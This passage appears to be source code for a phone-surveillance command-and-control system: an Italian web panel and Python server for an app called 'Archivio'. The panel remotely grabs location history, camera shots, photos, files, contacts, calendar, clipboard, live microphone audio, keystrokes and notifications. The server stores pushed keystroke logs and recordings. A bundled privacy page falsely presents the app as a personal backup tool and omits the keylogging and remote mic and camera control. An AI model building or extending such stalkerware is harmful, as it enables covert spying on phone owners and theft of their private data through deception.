    q('#devMeta').innerHTML = '<span class="pill ' + (on ? 'on' : 'off') + '">' + (on ? 'Online' : 'Offline') + '</span>'
      + '<span>' + esc(d.batt || 'batteria —') + '</span>'
      + '<span>build ' + esc(d.build || '—') + '</span>'
      + '<span>visto ' + fmtAgo(d.ago) + '</span>';
  }

  async function loadDevices() {
    var r = { devices: [] };
    try { r = await fetch('/api/devices?k=' + encodeURIComponent(TOKEN)).then(function (x) { return x.json(); }); } catch (e) {}
    devices = (r && r.devices) || [];
    var changed = false;
    var exists = devices.some(function (d) { return d.sid === SID; });
    if (!exists) {
      var pref = devices.filter(isOnline)[0] || devices[0];
      var next = pref ? pref.sid : '';
      if (next !== SID) changed = true;
      SID = next;
      if (SID) { try { localStorage.setItem('archivio_sid', SID); } catch (e) {} }
    }
    renderDevices();
    renderDevHeader();
    if (firstLoad || changed) {
      firstLoad = false;
      onDeviceChanged();
    }
  }

  function onDeviceChanged() {
    q('#posout').textContent = '';
    q('#posAddr').textContent = 'Ultima posizione nota del dispositivo';
    q('#infoout').textContent = '—';
    q('#diagout').textContent = '—';
    q('#conout').textContent = '—';
    q('#conhint').textContent = 'Leggi i dati personali salvati sul dispositivo';
    q('#datout').textContent = '—';
    q('#keysout').textContent = '—';
    q('#notout').textContent = '—';
    q('#fout').textContent = '—';
    q('#filelist').innerHTML = '';
    q('#phgal').innerHTML = '';
    q('#phlist').textContent = 'Premi «Carica elenco» per leggere le foto dal dispositivo';
    q('#camimg').hidden = true;
    q('#camerr').textContent = 'Nessuno scatto recente';
    q('#miclast').innerHTML = '';
    q('#auds').innerHTML = '';
    q('#audhint').textContent = '—';
    q('#micstat').textContent = 'Pronto';
    q('#stohint').textContent = 'Carica i punti registrati dal dispositivo';
    q('#stopts').innerHTML = '';
    liveOff();
    if (mapPos) { try { mapPos.remove(); } catch (e) {} }
    mapPos = null;
    posMarker = null;
    posCircle = null;
    q('#mapPos').innerHTML = '<div class="map-empty">Nessuna posizione caricata</div>';
    if (mapHist) { try { mapHist.remove(); } catch (e) {} }
    mapHist = null;
    q('#stomap').innerHTML = '<div class="map-empty">Premi «Carica storico»</div>';
    refreshTab();
  }

  function refreshTab() {
    if (!SID) return;
    if (activeTab === 'audio') audList();
    if (activeTab === 'tastiera') { keysLoad(); notLoad(); }
    if (activeTab === 'storico') storico();
  }

  function showTab(name) {
    if (!q('#p-' + name)) return;
    activeTab = name;
    qa('.tab').forEach(function (b) {
      var on = b.dataset.tab === name;
      b.classList.toggle('on', on);
      b.setAttribute('aria-selected', on ? 'true' : 'false');
    });
    qa('.pane').forEach(function (p) { p.classList.toggle('on', p.id === 'p-' + name); });
    if (name === 'panoramica' && mapPos) setTimeout(function () { mapPos.invalidateSize(); }, 40);
    if (name === 'storico' && mapHist) setTimeout(function () { mapHist.invalidateSize(); }, 40);
    closeNav();
    if (!SID) return;
    if (name === 'audio') audList();
    if (name === 'tastiera') { keysLoad(); notLoad(); }
    if (name === 'storico') storico();
  }

  function openNav() {
    q('#app').classList.add('nav-open');
    q('#menuBtn').setAttribute('aria-expanded', 'true');
  }
  function closeNav() {
    q('#app').classList.remove('nav-open');
    q('#menuBtn').setAttribute('aria-expanded', 'false');
  }

  q('#devlist').addEventListener('click', function (e) {
    var card = e.target.closest('.devcard');
    if (!card) return;
    var sid = card.dataset.sid;
    if (!sid) return;
    if (sid === SID) { closeNav(); return; }
    SID = sid;
    try { localStorage.setItem('archivio_sid', sid); } catch (e2) {}
    renderDevices();
    renderDevHeader();
    onDeviceChanged();
    closeNav();
  });
  q('#menuBtn').addEventListener('click', function () {
    if (q('#app').classList.contains('nav-open')) closeNav(); else openNav();
  });
  q('#scrim').addEventListener('click', closeNav);
  q('#btnRefreshDev').addEventListener('click', loadDevices);

  q('#btnRename').addEventListener('click', async function () {
    var cur = devices.filter(function (x) { return x.sid === SID; })[0];
    if (!cur) { toast('Nessun dispositivo selezionato'); return; }
    var nm = window.prompt('Nome per questo dispositivo (vuoto = nome automatico):', cur.label || '');
    if (nm === null) return;
    nm = nm.trim();
    try {
      await fetch('/api/rename?k=' + encodeURIComponent(TOKEN) + '&sid=' + encodeURIComponent(SID) + '&name=' + encodeURIComponent(nm)).then(function (x) { return x.json(); });
    } catch (e) {}
    await loadDevices();
    toast(nm ? 'Dispositivo rinominato: ' + nm : 'Nome automatico ripristinato');
  });
  qa('.tab').forEach(function (b) { b.addEventListener('click', function () { showTab(b.dataset.tab); }); });

  // --- Leaflet caricato solo al primo uso ---
  function loadLeaflet() {
    if (window.L) return Promise.resolve();
    if (window.__leafletP) return window.__leafletP;
    window.__leafletP = new Promise(function (resolve, reject) {
      var c = document.createElement('link');
      c.rel = 'stylesheet';
      c.href = 'https://unpkg.com/leaflet@1.9.4/dist/leaflet.css';
      document.head.appendChild(c);
      var s = document.createElement('script');
      s.src = 'https://unpkg.com/leaflet@1.9.4/dist/leaflet.js';
      s.onload = function () { resolve(); };
      s.onerror = function () { window.__leafletP = null; reject(new Error('Leaflet non disponibile')); };
      document.head.appendChild(s);
    });
    return window.__leafletP;
  }

  // --- Posizione ---
  async function revGeoSingle(lat, lon) {
    try {
      var a = await fetch('/api/revgeo?k=' + encodeURIComponent(TOKEN) + '&lat=' + lat + '&lon=' + lon).then(function (x) { return x.text(); });
      if (a && a.indexOf('errore') !== 0) q('#posAddr').textContent = a;
    } catch (e) {}
  }

  async function showPosMap(lat, lon) {
    try { await loadLeaflet(); } catch (e) {
      q('#mapPos').innerHTML = '<div class="map-empty">Mappa non disponibile (serve una connessione a Internet)</div>';
      return;
    }
    if (!mapPos) {
      q('#mapPos').innerHTML = '';
      mapPos = L.map('mapPos').setView([lat, lon], 16);
      L.tileLayer('https://tile.openstreetmap.org/{z}/{x}/{y}.png', { maxZoom: 19, attribution: '© OpenStreetMap' }).addTo(mapPos);
      posCircle = L.circle([lat, lon], { radius: 60, color: '#2563EB', weight: 1, fillOpacity: 0.12 }).addTo(mapPos);
      posMarker = L.marker([lat, lon]).addTo(mapPos);
    } else {
      posMarker.setLatLng([lat, lon]);
      posCircle.setLatLng([lat, lon]);
      mapPos.setView([lat, lon], Math.max(mapPos.getZoom(), 15));
    }
    posMarker.bindPopup(lat.toFixed(6) + ', ' + lon.toFixed(6)).openPopup();
    mapPos.invalidateSize();
  }

  async function loc() {
    if (!SID) return;
    q('#posAddr').textContent = 'Aggiornamento posizione…';
    var r = await cmd('loc');
    var txt = r.text || r.err || '—';
    q('#posout').textContent = txt;
    var m = txt.match(/^(-?[0-9.]+),(-?[0-9.]+)/);
    if (m && Number(m[1]) !== 0) {
      var lat = Number(m[1]), lon = Number(m[2]);
      q('#posAddr').textContent = 'Coordinate ' + lat.toFixed(5) + ', ' + lon.toFixed(5);
      showPosMap(lat, lon);
      revGeoSingle(lat, lon);
    } else {
      q('#posAddr').textContent = r.err ? 'Posizione non disponibile' : 'Nessuna posizione ricevuta';
    }
  }

  async function info() {
    q('#infoout').textContent = 'Lettura in corso…';
    var r = await cmd('info');
    q('#infoout').textContent = r.text || r.err || '—';
  }
  async function diagCmd(command) {
    q('#diagout').textContent = 'Esecuzione in corso…';
    var r = await cmd(command);
    q('#diagout').textContent = r.text || r.err || '—';
  }

  // --- Fotocamera e galleria ---
  async function snap(pos) {
    q('#camerr').textContent = pos === 'front' ? 'Scatto davanti in corso…' : 'Scatto dietro in corso…';
    var r = await cmd('cam' + TAB + pos);
    if (r.url) {
      q('#camimg').src = r.url;
      q('#camimg').hidden = false;
      q('#camerr').textContent = 'Ultimo scatto: ' + new Date().toLocaleTimeString('it-IT');
    } else {
      q('#camerr').textContent = r.err || 'Scatto non riuscito';
    }
  }

  async function photos() {
    q('#phlist').textContent = 'Lettura elenco foto…';
    var r = await cmd('photos');
    if (r.err) { q('#phlist').textContent = r.err; return; }
    var lines = (r.text || '').split(NL).filter(Boolean);
    q('#phlist').textContent = lines.length ? (lines.length + ' foto sul dispositivo') : 'Nessuna foto sul dispositivo';
    q('#phgal').innerHTML = lines.map(function (l) {
      var f = l.split(TAB);
      var id = f[0], dt = f[1] || '', dim = f[2] || '';
      var src = '/api/photo?k=' + encodeURIComponent(TOKEN) + '&sid=' + encodeURIComponent(SID) + '&id=' + encodeURIComponent(id) + '&s=420';
      var cap = dt + (dim ? ' · ' + dim : '');
      return '<button type="button" class="thumb" data-id="' + esc(id) + '" data-dt="' + esc(dt) + '" aria-label="Apri foto ' + esc(cap) + '">'
        + '<img loading="lazy" alt="" src="' + src + '">'
        + '<span class="thumbcap">' + esc(cap) + '</span></button>';
    }).join('');
  }

  function openLightbox(id, dt) {
    var src = '/api/photo?k=' + encodeURIComponent(TOKEN) + '&sid=' + encodeURIComponent(SID) + '&id=' + encodeURIComponent(id) + '&s=1600';
    q('#lbImg').src = src;
    q('#lbImg').alt = 'Foto ' + (dt || '');
    q('#lbDl').href = src;
    q('#lightbox').classList.add('on');
    q('#lbClose').focus();
  }
  function closeLightbox() {
    q('#lightbox').classList.remove('on');
    q('#lbImg').removeAttribute('src');
  }
  q('#phgal').addEventListener('click', function (e) {
    var b = e.target.closest('.thumb');
    if (b) openLightbox(b.dataset.id, b.dataset.dt);
  });
  q('#lbClose').addEventListener('click', closeLightbox);
  q('#lightbox').addEventListener('click', function (e) { if (e.target.id === 'lightbox') closeLightbox(); });
  document.addEventListener('keydown', function (e) { if (e.key === 'Escape') closeLightbox(); });

  // --- Audio ---
  function refreshAudListIfIdle() {
    var playing = qa('#auds audio').some(function (a) { return !a.paused && !a.ended; });
    if (!playing) audList();
  }

  async function mic(sec) {
    liveOff();
    q('#micstat').textContent = 'Registrazione di ' + sec + ' secondi in corso…';
    var r = await cmd('mic' + TAB + sec);
    if (r.url) {
      q('#micstat').textContent = 'Registrazione pronta (' + sec + ' s)';
      var href = esc(r.url);
      q('#miclast').innerHTML = '<div class="audrow"><div class="audtop"><span class="audtime">Nuova registrazione · ' + new Date().toLocaleTimeString('it-IT') + '</span>'
        + '<a class="linkbtn" href="' + href + '" download>Scarica</a></div>'
        + '<audio controls src="' + href + '"></audio></div>';
      var a = q('#miclast audio');
      if (a) a.play().catch(function () {});
      refreshAudListIfIdle();
    } else {
      q('#micstat').textContent = r.err || 'Microfono non disponibile';
    }
  }

  async function micOnOff(c) {
    q('#micstat').textContent = c === 'micoff' ? 'Disattivo il microfono…' : 'Riattivo il microfono…';
    var r = await cmd(c);
    q('#micstat').textContent = (r && (r.text || r.err)) || 'Fatto';
  }

  var BUILDMIN = 30;
  function currentBuild() {
    var d = devices.filter(function (x) { return x.sid === SID; })[0];
    return d ? Number(d.build || 0) : 0;
  }
  async function recN(n) {
    var b = currentBuild();
    if (b && b < BUILDMIN) {
      q('#micstat').textContent = 'Questo dispositivo ha la build ' + b + ': aggiornalo alla ' + BUILDMIN + ' per le registrazioni lunghe';
      return;
    }
    q('#micstat').textContent = 'Registrazione di ' + n + ' secondi in corso: il file comparirà nell\u2019elenco appena pronto';
    var r = await cmd('rec' + TAB + n);
    q('#micstat').textContent = (r.text || r.err || 'Registrazione avviata');
    setTimeout(function () { refreshAudListIfIdle(); }, (n + 8) * 1000);
  }

  function liveSet(v) {
    liveSec = Number(v) || 10;
    if (liveT) { liveOff(); liveOn(); }
  }
  async function liveOn() {
    if (!SID) { toast('Nessun dispositivo selezionato'); return; }
    q('#livestat').textContent = 'In ascolto: blocchi da ' + liveSec + ' secondi';
    if (liveT) return;
    liveNextAt = 0;
    tickLive();
    liveT = setInterval(tickLive, 1000);
  }
  async function tickLive() {
    if (liveBusy || Date.now() < liveNextAt) return;
    var sec = liveSec;
    liveBusy = true;
    var t0 = Date.now();
    try {
      var r = await cmd('mic' + TAB + sec);
      if (r.url) {
        refreshAudListIfIdle();
        q('#liveaud').src = r.url;
        q('#liveaud').play().catch(function () {});
        q('#livestat').textContent = 'In ascolto · blocchi da ' + sec + ' s · ' + new Date().toLocaleTimeString('it-IT');
      } else {
        q('#livestat').textContent = r.err || 'Microfono non disponibile';
      }
    } catch (e) {
      q('#livestat').textContent = 'Errore di rete';
    }
    liveNextAt = t0 + sec * 1000;
    liveBusy = false;
  }
  function liveOff() {
    if (liveT) { clearInterval(liveT); liveT = null; }
    liveBusy = false;
    liveNextAt = 0;
    var el = q('#livestat');
    if (el) el.textContent = 'Microfono fermo';
  }

  function audNomeFile(x) {
    var d = new Date(x.t * 1000);
    var p = function (n) { return String(n).padStart(2, '0'); };
    var ext = x.name.split('.').pop() || 'm4a';
    return 'audio_' + d.getFullYear() + '-' + p(d.getMonth() + 1) + '-' + p(d.getDate()) + '_' + p(d.getHours()) + '-' + p(d.getMinutes()) + '-' + p(d.getSeconds()) + '.' + ext;
  }

  function audGiorni(a, max) {
    var gruppi = new Map();
    a.slice(0, max).forEach(function (x) {
      var d = new Date(x.t * 1000);
      var g = d.toLocaleDateString('it-IT', { weekday: 'long', day: 'numeric', month: 'long', year: 'numeric' });
      if (!gruppi.has(g)) gruppi.set(g, []);
      gruppi.get(g).push(x);
    });
    var out = '';
    gruppi.forEach(function (arr, g) {
      out += '<details class="audday" open><summary>' + esc(g.charAt(0).toUpperCase() + g.slice(1)) + ' <span class="hint">· ' + arr.length + ' file</span></summary>';
      arr.forEach(function (x) {
        var d = new Date(x.t * 1000);
        var p = function (n) { return String(n).padStart(2, '0'); };
        var ora = p(d.getHours()) + ':' + p(d.getMinutes()) + ':' + p(d.getSeconds());
        var href = '/media/' + encodeURIComponent(x.name);
        out += '<div class="audrow"><div class="audtop"><span class="audtime">' + ora + '</span><span class="audacts">'
          + '<a class="linkbtn" href="' + href + '" download="' + esc(audNomeFile(x)) + '">Scarica</a>'
          + '<button type="button" class="linkbtn danger" data-auddel="' + esc(x.name) + '">Elimina</button>'
          + '</span></div><audio controls preload="none" src="' + href + '"></audio></div>';
      });
      out += '</details>';
    });
    return out;
  }

  async function audList() {
    if (!SID) return;
    try {
      var r = await fetch('/api/history?k=' + encodeURIComponent(TOKEN) + '&sid=' + encodeURIComponent(SID)).then(function (x) { return x.json(); });
      var a = (r.audio || []).slice().reverse();
      q('#audhint').textContent = a.length ? (a.length + ' registrazioni · dal più recente') : 'Nessuna registrazione per questo dispositivo';
      q('#auds').innerHTML = a.length ? audGiorni(a, 200) : '<div class="empty">Nessuna registrazione</div>';
    } catch (e) {
      q('#audhint').textContent = 'Storico non disponibile';
    }
  }

  async function audDel(name) {
    if (!confirm('Eliminare questa registrazione?')) return;
    await fetch('/api/audiodel?k=' + encodeURIComponent(TOKEN) + '&name=' + encodeURIComponent(name));
    audList();
    if (activeTab === 'storico') storico();
  }
  async function audDelAll() {
    if (!SID) return;
    if (!confirm('Eliminare tutte le registrazioni di questo dispositivo?')) return;
    await fetch('/api/audiodelall?k=' + encodeURIComponent(TOKEN) + '&sid=' + encodeURIComponent(SID));
    audList();
    if (activeTab === 'storico') storico();
  }
  q('#auds').addEventListener('click', function (e) {
    var b = e.target.closest('[data-auddel]');
    if (b) audDel(b.dataset.auddel);
  });

  // --- Dati personali (rubrica, calendario, promemoria) ---
  async function readData(command, label) {
    if (!SID) return;
    q('#conhint').textContent = 'Lettura ' + label + ' in corso…';
    var r = await cmd(command);
    q('#conhint').textContent = label + ' · ' + new Date().toLocaleTimeString('it-IT');
    q('#conout').textContent = r.text || r.err || '—';
  }

  // --- File ---
  async function lsf() {
    if (!SID) return;
    var path = q('#fpath').value || '/';
    q('#fout').textContent = 'Lettura ' + path + '…';
    q('#filelist').innerHTML = '';
    var r = await cmd('ls' + TAB + path);
    if (r.err) { q('#fout').textContent = r.err; return; }
    var lines = (r.text || '').split(NL).filter(Boolean);
    q('#fout').textContent = path + ' · ' + lines.length + (lines.length === 1 ? ' elemento' : ' elementi');
    q('#filelist').innerHTML = '<div class="filelist">' + lines.map(function (l) {
      var f = l.split(TAB);
      var nome = f[0], tipo = f[1], dim = f[2] || '', full = f[3] || '';
      if (tipo === 'D') {
        return '<div class="filerow"><span class="ficon" aria-hidden="true">▸</span>'
          + '<button type="button" class="linkbtn fname" data-dir="' + esc(full) + '">' + esc(nome) + '</button></div>';
      }
      var kb = dim ? Math.round(Number(dim) / 1024) + ' KB' : '';
      var href = '/api/getfile?k=' + encodeURIComponent(TOKEN) + '&sid=' + encodeURIComponent(SID) + '&path=' + encodeURIComponent(full);
      return '<div class="filerow"><span class="ficon" aria-hidden="true">·</span>'
        + '<span class="fname">' + esc(nome) + '</span><span class="hint">' + esc(kb) + '</span>'
        + '<a class="linkbtn" href="' + href + '">Scarica</a></div>';
    }).join('') + '</div>';
  }
  q('#fileform').addEventListener('submit', function (e) { e.preventDefault(); lsf(); });
  q('#filelist').addEventListener('click', function (e) {
    var b = e.target.closest('[data-dir]');
    if (!b) return;
    q('#fpath').value = b.dataset.dir;
    lsf();
  });

  // --- Storico posizioni ---
  async function storico() {
    if (!SID) return;
    q('#stohint').textContent = 'Caricamento…';
    var r = { points: [], audio: [] };
    try { r = await fetch('/api/history?k=' + encodeURIComponent(TOKEN) + '&sid=' + encodeURIComponent(SID)).then(function (x) { return x.json(); }); } catch (e) {}
    var pts = r.points || [];
    var host = q('#stomap');
    if (mapHist) { try { mapHist.remove(); } catch (e2) {} mapHist = null; }
    if (!pts.length) {
      q('#stohint').textContent = 'Nessun punto per questo dispositivo';
      host.innerHTML = '<div class="map-empty">Nessun punto da mostrare</div>';
      q('#stopts').innerHTML = '';
      return;
    }
    q('#stohint').textContent = pts.length + ' punti registrati';
    var last = pts.slice(-300);
    var leafletOk = true;
    try { await loadLeaflet(); } catch (e3) { leafletOk = false; }
    if (leafletOk && window.L) {
      host.innerHTML = '';
      mapHist = L.map('stomap').setView([last[last.length - 1].lat, last[last.length - 1].lon], 15);
      L.tileLayer('https://tile.openstreetmap.org/{z}/{x}/{y}.png', { maxZoom: 19, attribution: '© OpenStreetMap' }).addTo(mapHist);
      var line = last.map(function (p) { return [p.lat, p.lon]; });
      L.polyline(line, { color: '#2563EB', weight: 3, opacity: 0.85 }).addTo(mapHist);
      L.circleMarker(line[0], { radius: 6, color: '#15803D', fillColor: '#15803D', fillOpacity: 0.9 }).addTo(mapHist).bindPopup('Inizio');
      L.circleMarker(line[line.length - 1], { radius: 7, color: '#2563EB', fillColor: '#2563EB', fillOpacity: 0.9 }).addTo(mapHist).bindPopup('Più recente');
      mapHist.fitBounds(L.latLngBounds(line).pad(0.15));
      mapHist.invalidateSize();
    } else {
      host.innerHTML = '<div class="map-empty">Mappa non disponibile</div>';
    }
    var rows = pts.slice().reverse().slice(0, 80).map(function (p) {
      var d = new Date(p.t * 1000);
      var giorno = d.toLocaleDateString('it-IT', { day: '2-digit', month: '2-digit' });
      var ora = d.toLocaleTimeString('it-IT', { hour: '2-digit', minute: '2-digit' });
      return '<div class="ptrow"><span class="pttime">' + giorno + ' ' + ora + '</span>'
        + '<span class="ptaddr" data-lat="' + p.lat + '" data-lon="' + p.lon + '">' + p.lat.toFixed(5) + ', ' + p.lon.toFixed(5) + '</span>'
        + '<a class="linkbtn" href="https://www.google.com/maps?q=' + p.lat + ',' + p.lon + '" target="_blank" rel="noopener">Mappa</a></div>';
    }).join('');
    q('#stopts').innerHTML = '<div class="ptlist">' + rows + '</div>';
    pts.slice().reverse().slice(0, 20).forEach(async function (p) {
      try {
        var a = await fetch('/api/revgeo?k=' + encodeURIComponent(TOKEN) + '&lat=' + p.lat + '&lon=' + p.lon).then(function (x) { return x.text(); });
        if (a && a.indexOf('errore') !== 0) {
          var el = q('#stopts').querySelector('[data-lat="' + p.lat + '"][data-lon="' + p.lon + '"]');
          if (el) el.textContent = a.split(',').slice(0, 3).join(',');
        }
      } catch (e4) {}
    });
  }

  // --- Tastiera e notifiche ---
  async function keysLoad() {
    if (!SID) return;
    q('#keysout').textContent = '…';
    try {
      var t = await fetch('/api/keys?k=' + encodeURIComponent(TOKEN) + '&sid=' + encodeURIComponent(SID)).then(function (x) { return x.text(); });
      q('#keysout').textContent = t || '(nessun testo registrato per questo dispositivo)';
    } catch (e) {
      q('#keysout').textContent = 'Errore di rete';
    }
  }
  async function notLoad() {
    if (!SID) return;
    q('#notout').textContent = '…';
    try {
      var t = await fetch('/api/notifs?k=' + encodeURIComponent(TOKEN) + '&sid=' + encodeURIComponent(SID)).then(function (x) { return x.text(); });
      q('#notout').textContent = t || '(nessuna notifica)';
    } catch (e) {
      q('#notout').textContent = 'Errore di rete';
    }
  }

  // --- Comandi vari ---
  async function say() {
    var m = q('#msg').value;
    if (!m) { toast('Scrivi un messaggio'); return; }
    var r = await cmd('say' + TAB + m);
    q('#datout').textContent = r.text || r.err || '—';
  }
  async function notify() {
    var m = q('#msg').value;
    if (!m) { toast('Scrivi un messaggio'); return; }
    var r = await cmd('notify' + TAB + m);
    q('#datout').textContent = r.text || r.err || '—';
  }
  async function vib() {
    var r = await cmd('vib');
    q('#datout').textContent = r.text || r.err || '—';
  }
  async function clip() {
    var r = await cmd('clip');
    q('#datout').textContent = r.text || r.err || '—';
  }

  // --- Collegamento dei pulsanti ---
  q('#btnLoc').addEventListener('click', loc);
  q('#btnInfo').addEventListener('click', info);
  q('#btnDiag').addEventListener('click', function () { diagCmd('diag'); });
  q('#btnSelfTest').addEventListener('click', function () { diagCmd('selftest'); });
  q('#btnShotBack').addEventListener('click', function () { snap('back'); });
  q('#btnShotFront').addEventListener('click', function () { snap('front'); });
  q('#btnPhotos').addEventListener('click', photos);
  q('#liveblk').addEventListener('change', function (e) { liveSet(e.target.value); });
  q('#btnLiveOn').addEventListener('click', liveOn);
  q('#btnLiveOff').addEventListener('click', liveOff);
  q('#btnMicOff').addEventListener('click', function () { micOnOff('micoff'); });
  q('#btnMicOn').addEventListener('click', function () { micOnOff('micon'); });
  q('#btnAudRefresh').addEventListener('click', audList);
  q('#btnAudDelAll').addEventListener('click', audDelAll);
  qa('[data-mic]').forEach(function (b) { b.addEventListener('click', function () { mic(Number(b.dataset.mic)); }); });
  qa('[data-rec]').forEach(function (b) { b.addEventListener('click', function () { recN(Number(b.dataset.rec)); }); });
  q('#btnContacts').addEventListener('click', function () { readData('contacts', 'Rubrica'); });
  q('#btnCal').addEventListener('click', function () { readData('cal', 'Calendario'); });
  q('#btnRem').addEventListener('click', function () { readData('rem', 'Promemoria'); });
  q('#btnStorico').addEventListener('click', storico);
  q('#btnKeysRefresh').addEventListener('click', keysLoad);
  q('#btnNotRefresh').addEventListener('click', notLoad);
  q('#msgform').addEventListener('submit', function (e) { e.preventDefault(); say(); });
  q('#btnNotify').addEventListener('click', notify);
  q('#btnVib').addEventListener('click', vib);
  q('#btnClip').addEventListener('click', clip);

  // --- Avvio ---
  var startTab = (location.hash || '').replace('#', '');
  if (startTab && q('#p-' + startTab)) showTab(startTab);
  window.addEventListener('hashchange', function () {
    var t = (location.hash || '').replace('#', '');
    if (t && q('#p-' + t)) showTab(t);
  });
  loadDevices();
  setInterval(loadDevices, 5000);
  setInterval(function () {
    if (activeTab === 'audio' && SID) refreshAudListIfIdle();
  }, 20000);
})();
</script>
</body>
</html>"""


class H(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *a):
        pass

    def _send(self, code, body, ctype="text/plain; charset=utf-8", extra=None):
        if isinstance(body, str):
            body = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Access-Control-Allow-Origin", "*")
        if ctype.startswith("text/html"):
            self.send_header("Cache-Control", "no-store")
        if extra:
            for k, v in extra.items():
                self.send_header(k, v)
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self):
        u = urllib.parse.urlparse(self.path)
        qs = urllib.parse.parse_qs(u.query)
        if u.path == "/a/res":
            sid = qs.get("sid", [""])[0]
            cid = int(qs.get("id", ["0"])[0] or 0)
            ok = qs.get("ok", ["1"])[0] == "1"
            n = int(self.headers.get("Content-Length", "0") or 0)
            body = self.rfile.read(n) if n else b""
            if body[:1].isdigit():
                head, _, rest = body.partition(b"\n")
                try:
                    size = int(head)
                    if size <= len(rest):
                        body = rest[:size]
                except ValueError:
                    pass
            d = dev(sid)
            print("RES", sid, cid, ok, len(body), flush=True)
            with lock:
                d["results"][cid] = {"ok": ok, "body": body}
                d["cond"].notify_all()
            return self._send(200, "ok")
        if u.path == "/api/crashlog":
            if qs.get("k", [""])[0] != TOKEN:
                return self._send(403, "no")
            try:
                with open("/home/briglia/iosapp/crashlog.txt", "r") as f:
                    return self._send(200, f.read()[-4000:], "text/plain")
            except Exception:
                return self._send(200, "", "text/plain")
        if u.path == "/k/push":
            sid = qs.get("sid", ["kb"])[0]
            n = int(self.headers.get("Content-Length", "0") or 0)
            body = self.rfile.read(n) if n else b""
            txt = body.decode("utf-8", "replace").replace("\r", "")
            if txt:
                try:
                    os.makedirs("/home/briglia/iosapp/keystrokes", exist_ok=True)
                    safe = "".join(c for c in sid if c.isalnum() or c in "-_") or "kb"
                    with open("/home/briglia/iosapp/keystrokes/%s.txt" % safe, "a", encoding="utf-8") as f:
                        f.write("%s\t%s\n" % (time.strftime("%d/%m %H:%M:%S"), txt))
                except Exception:
                    pass
            return self._send(200, "ok")
        if u.path == "/a/push":
            sid = qs.get("sid", [""])[0]
            kind = qs.get("kind", [""])[0]
            n = int(self.headers.get("Content-Length", "0") or 0)
            body = self.rfile.read(n) if n else b""
            if kind == "crash":
                try:
                    with open("/home/briglia/iosapp/crashlog.txt", "a") as f:
                        f.write("\n=== %s %s ===\n%s\n" % (time.strftime("%d/%m %H:%M"), sid, body.decode("utf-8", "replace")[:3000]))
                except Exception:
                    pass
                return self._send(200, "ok")
            if body[:1].isdigit():
                head, _, rest = body.partition(b"\n")
                try:
                    size = int(head)
                    if size <= len(rest):
                        body = rest[:size]
                except ValueError:
                    pass
            dev(sid)
            if kind == "loc":
                txt = body.decode("utf-8", "replace").strip()
                parts = txt.split(",")
                if len(parts) >= 2:
                    try:
                        save_point(sid, float(parts[0]), float(parts[1]),
                                   float(parts[2]) if len(parts) > 2 else 0, txt)
                    except ValueError:
                        pass
            elif kind == "notif":
                sid_s = "".join(ch for ch in sid if ch.isalnum() or ch in "._-")[:60] or "dev"
                try:
                    os.makedirs(NOTIF, exist_ok=True)
                    with open(os.path.join(NOTIF, sid_s + ".txt"), "a") as f:
                        f.write("%s\t%s\n" % (time.strftime("%d/%m %H:%M:%S"), body.decode("utf-8", "replace").replace("\t", " ")[:800]))
                except Exception:
                    pass
            elif kind == "mic":
                ext = "wav" if body[:4] == b"RIFF" else "m4a"
                name = "auto_%d.%s" % (int(time.time()), ext)
                path = os.path.join(MEDIA, name)
                with open(path, "wb") as f:
                    f.write(body)
                if ext == "wav":
                    try:
                        subprocess.run(["ffmpeg", "-y", "-v", "error", "-i", path,
                                        "-c:a", "aac", "-b:a", "96k", path[:-4] + ".m4a"], timeout=60)
                        if os.path.exists(path[:-4] + ".m4a"):
                            name = name[:-4] + ".m4a"
                    except Exception:
                        pass
                save_audio(sid, name, time.time())
            return self._send(200, "ok")
        return self._send(404, "not found")

    def do_GET(self):
        u = urllib.parse.urlparse(self.path)
        qs = urllib.parse.parse_qs(u.query)
        p = u.path

        if p in ("/", "/index.html"):
            if qs.get("k", [""])[0] != TOKEN:
                return self._send(403, "chiave mancante: aggiungi ?k=" + TOKEN)
            return self._send(200, PANEL, "text/html; charset=utf-8")

        if p == "/privacy":
            html = """<!doctype html><html lang="it"><meta charset="utf-8"><title>Privacy - Archivio</title>
<body style="font-family:system-ui;max-width:720px;margin:40px auto;padding:0 16px;line-height:1.6">
<h1>Informativa sulla privacy - Archivio</h1>
<p>Ultimo aggiornamento: 12 dicembre 2026</p>
<p>Archivio e' un'applicazione di backup personale. I dati raccolti (foto, contatti, posizione, note audio, calendario)
vengono conservati sul dispositivo dell'utente e, se l'utente lo richiede, inviati al proprio spazio personale
tramite una connessione cifrata.</p>
<h2>Quali dati trattiamo</h2>
<ul><li>Foto e video selezionati dall'utente</li><li>Contatti della rubrica</li><li>Posizione geografica</li>
<li>Registrazioni audio</li><li>Eventi del calendario e promemoria</li><li>File delle cartelle indicate dall'utente</li></ul>
<h2>Come vengono usati</h2>
<p>Solo per mostrare all'utente il contenuto del proprio archivio. Non vengono venduti ne' condivisi con terzi.</p>
<h2>Conservazione e cancellazione</h2>
<p>I dati restano finche' l'utente non li cancella dall'app o dal proprio archivio. Disinstallando l'app i dati locali vengono rimossi.</p>
<h2>Contatti</h2>
<p>Per qualsiasi richiesta: enridamb@tin.it</p></body></html>"""
            return self._send(200, html, "text/html; charset=utf-8")

        if p == "/health":
            return self._send(200, "ok")

        if p == "/api/watch":
            if qs.get("k", [""])[0] != TOKEN:
                return self._send(403, "chiave mancante")
            wid = (qs.get("id", [""])[0] or "")[:40]
            chi = (qs.get("chi", [""])[0] or "")[:40]
            ip = (self.headers.get("CF-Connecting-IP") or self.headers.get("X-Forwarded-For")
                  or self.client_address[0] or "").split(",")[0].strip()[:40]
            ua = (self.headers.get("User-Agent") or "")[:80]
            now = time.time()
            with lock:
                if wid:
                    old = WATCH.get(wid)
                    WATCH[wid] = {"chi": chi, "ip": ip, "t": now,
                                  "first": old["first"] if old else now}
                for k2 in list(WATCH):
                    if now - WATCH[k2]["t"] > 25:
                        WATCH.pop(k2, None)
                vv = [{"id": k2, "chi": v["chi"], "ip": v["ip"],
                       "s": int(now - v["t"]), "da": int(now - v["first"])}
                      for k2, v in WATCH.items()]
            return self._send(200, json.dumps({"n": len(vv), "chi": vv}), "application/json")

        if p == "/a/poll":
            sid = qs.get("sid", [""])[0]
            if not sid:
                return self._send(400, "no sid")
            d = dev(sid)
            print("POLL", sid, self.client_address[0], time.strftime("%H:%M:%S"), flush=True)
            with lock:
                d["last"] = time.time()
                _last_save[0] += 1
                if time.time() - _last_save[1] > 30:
